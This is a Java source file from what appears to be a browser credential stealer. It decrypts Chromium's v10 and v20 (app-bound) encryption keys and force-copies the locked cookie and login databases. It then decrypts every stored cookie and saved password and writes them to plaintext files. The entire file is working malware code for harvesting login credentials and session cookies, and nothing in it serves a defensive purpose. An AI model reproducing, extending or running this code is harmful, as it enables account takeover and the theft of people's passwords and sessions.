package app;

import java.nio.charset.StandardCharsets;
import java.nio.file.*;
import java.util.*;

public class Chromium {

    public static void extract(Browser browser, Path outDir) {
        Path userData = browser.userData();
        if (!Files.isDirectory(userData)) return;

        State state = State.parse(userData.resolve("Local State"));

        byte[] v10Key = null;
        if (state.encKey() != null) {
            try {
                v10Key = Dpapi.decrypt(state.encKey());
                System.out.println("  [+] v10 key ok");
            } catch (Exception e) {
                System.out.println("  [-] v10 key: " + e.getMessage());
            }
        }

        List<Profile> profiles = Profile.scan(userData);

        byte[] v20Key = null;
        if (state.abeKey() != null) {
            v20Key = Scan.key(browser);
            if (v20Key != null) System.out.println("  [+] v20 key ok (" + v20Key.length + " bytes)");
            else System.out.println("  [-] v20 key fail");
        }

        for (Profile prof : profiles) {
            List<String[]> cookies = new ArrayList<>();
            List<String[]> passwords = new ArrayList<>();

            Path cookieSrc = prof.cookieDb();
            if (Files.exists(cookieSrc)) {
                String cSql = "SELECT host_key, name, encrypted_value, path, is_secure, expires_utc FROM cookies";
                java.util.function.Function<java.sql.ResultSet, Object[]> cMap = rs -> {
                    try {
                        return new Object[]{
                                rs.getString(1), rs.getString(2), rs.getBytes(3),
                                rs.getString(4), rs.getInt(5), rs.getLong(6)};
                    } catch (Exception e) { return null; }
                };
                Path tmp = Db.copyForced(cookieSrc, browser.exeName());
                List<Object[]> rows;
                if (tmp != null) {
                    rows = Db.query(tmp, cSql, cMap);
                    Db.cleanup(tmp);
                } else {
                    rows = Db.queryDirect(cookieSrc, cSql, cMap);
                }
                for (var r : rows) {
                    byte[] blob = (byte[]) r[2];
                    String val = dec(v10Key, v20Key, blob, true);
                    if (val != null && !val.isEmpty()) {
                        cookies.add(Netscape.cookie(
                                (String) r[0], (String) r[3], (int) r[4], (long) r[5],
                                (String) r[1], val));
                    }
                }
            }

            Path loginSrc = prof.loginDb();
            if (Files.exists(loginSrc)) {
                String lSql = "SELECT origin_url, username_value, password_value FROM logins";
                java.util.function.Function<java.sql.ResultSet, Object[]> lMap = rs -> {
                    try {
                        return new Object[]{rs.getString(1), rs.getString(2), rs.getBytes(3)};
                    } catch (Exception e) { return null; }
                };
                Path tmp = Db.copy(loginSrc);
                List<Object[]> rows;
                if (tmp != null) {
                    rows = Db.query(tmp, lSql, lMap);
                    Db.cleanup(tmp);
                } else {
                    rows = Db.queryDirect(loginSrc, lSql, lMap);
                }
                for (var r : rows) {
                    String user = (String) r[1];
                    if (user == null || user.isEmpty()) continue;
                    String pass = dec(v10Key, v20Key, (byte[]) r[2], false);
                    if (pass != null && !pass.isEmpty())
                        passwords.add(new String[]{(String) r[0], user, pass});
                }
            }

            String tag = browser.label() + "_" + prof.name.toLowerCase().replace(" ", "_");
            if (!cookies.isEmpty()) {
                Netscape.cookies(outDir.resolve(tag + "_cookies.txt"), cookies);
                System.out.println("  [+] " + prof.name + " cookies: " + cookies.size());
            }
            if (!passwords.isEmpty()) {
                Netscape.passwords(outDir.resolve(tag + "_passwords.txt"), passwords);
                System.out.println("  [+] " + prof.name + " passwords: " + passwords.size());
            }
        }
    }

    private static String dec(byte[] v10Key, byte[] v20Key, byte[] blob, boolean cookie) {
        if (blob == null || blob.length == 0) return "";
        String pfx = Aes.prefix(blob);
        if ("v10".equals(pfx))
            return v10Key != null ? Aes.str(v10Key, blob, false) : null;
        if ("v20".equals(pfx))
            return v20Key != null ? Aes.str(v20Key, blob, cookie) : null;
        try {
            return new String(Dpapi.decrypt(blob), StandardCharsets.UTF_8);
        } catch (Exception e) {
            return null;
        }
    }
}
